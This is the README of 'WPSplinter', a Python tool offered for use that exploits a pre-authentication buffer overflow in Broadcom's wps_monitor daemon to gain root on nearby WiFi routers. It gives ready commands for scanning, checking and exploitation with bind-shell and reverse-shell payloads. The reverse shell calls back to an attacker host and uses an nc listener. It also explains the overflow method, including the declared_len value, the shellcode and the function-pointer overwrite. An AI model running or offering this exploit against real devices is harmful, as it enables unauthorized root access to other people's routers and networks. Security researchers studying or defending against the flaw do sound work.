# WPSplinter

Pre-authentication remote code execution over WiFi against Broadcom-based routers. No WiFi password required, only proximity.


## Vulnerability

Broadcom's `wps_monitor` daemon handles WPS on many consumer routers. Its EAP-WSC fragment reassembly path contains a buffer overflow: when a client sends a fragmented message, the daemon stores fragments in a fixed 2048-byte buffer but validates incoming data against `declared_len`, a 16-bit value controlled by the attacker, instead of the actual buffer size. Setting `declared_len = 0xFFFF` bypasses the bounds check entirely, and a second fragment overflows into adjacent struct fields including function pointers that execute on the next EAP event.

The overflow is reachable before any authentication. An attacker within WiFi range can achieve root code execution without knowing the network password, the WPS PIN or any credentials.

Based on Quentin Kaiser's [broadcom-wps](https://github.com/qkaiser/broadcom-wps) research. 

<br>

## Usage

```
sudo python3 WPSSplinter.py -i <iface> --mode <analyze|check|rce> [options]
```

| Mode | Description |
|---|---|
| `analyze` | Scan all nearby networks and check every WPS-enabled AP |
| `check` | Non-destructive vulnerability check against one AP |
| `rce` | Exploit - deliver shellcode to the target |

RCE payloads:

| Option | Payload |
|---|---|
| *(default)* | Create file `/tmp/wpspwn` on the router |
| `--bindport PORT` | Bind shell - connect with `nc <router_ip> PORT` |
| `--lhost IP --lport PORT` | Reverse shell - start `nc -lvnp PORT` first |

<br>

## Examples

Scan and check all nearby networks:

```bash
sudo python3 WPSSplinter.py -i wlan0mon --mode analyze
```

Check one AP by SSID (-s) or BSSID (-b):

```bash
sudo python3 WPSSplinter.py -i wlan0mon -s vulnerable --mode check
```

![check](https://raw.githubusercontent.com/ricardojoserf/ricardojoserf.github.io/refs/heads/master/images/wpssplinter/check.png)

Bind shell:

```bash
sudo python3 WPSSplinter.py -i wlan0mon -s vulnerable --mode rce --bindport 1337
```

Reverse shell:

```bash
sudo python3 WPSSplinter.py -i wlan0mon -s vulnerable --mode rce --lhost 192.168.1.36 --lport 443
```

![rev0](https://raw.githubusercontent.com/ricardojoserf/ricardojoserf.github.io/refs/heads/master/images/wpssplinter/reversa0.png)

![rev1](https://raw.githubusercontent.com/ricardojoserf/ricardojoserf.github.io/refs/heads/master/images/wpssplinter/reversa1.png)


<br>

## Requirements

- Linux with a WiFi adapter supporting monitor mode and frame injection
- Python 3 + [Scapy](https://scapy.net/) (`pip install scapy`)

```bash
sudo airmon-ng check kill
sudo airmon-ng start wlan0
```


<br>

## Target

Developed and tested against MitraStar GPT-2541GNAC. Other routers running the same Broadcom `wps_monitor` binary may be exploitable with this same tool: the overflow and struct layout are specific to the binary, not the router model.


<br>

## How it works

1. **Scan** - Finds the target AP by BSSID or ESSID (channel-hopping across 1–13)

2. **Handshake** - Authenticates and associates to the AP with a WPS Information Element, then initiates an EAP-WSC session (EAPOL-Start → EAP-Identity → WSC_Start)

3. **Check** - Sends a single fragment declaring `declared_len=0xFFFF`. If the AP replies with FRAG_ACK, the bounds check is bypassed - vulnerability confirmed, no crash

4. **RCE** - Sends two fragments: the first carries shellcode + fake structs inside the buffer, the second overflows past the buffer to overwrite a function pointer with the shellcode address. The next EAP event triggers execution as root

Shellcodes are MIPS32 BE and use `fork()` so the parent `wps_monitor` exits cleanly while the child runs the payload (reverse shell, bind shell or file creation proof).


<br>

## Disclaimer

Authorized security testing and research only. Only use against devices you own or have explicit written permission to test. Unauthorized access to computer systems is illegal.


<br>

## Credits

- Vulnerability class discovered by [Quentin Kaiser](https://github.com/qkaiser/broadcom-wps)
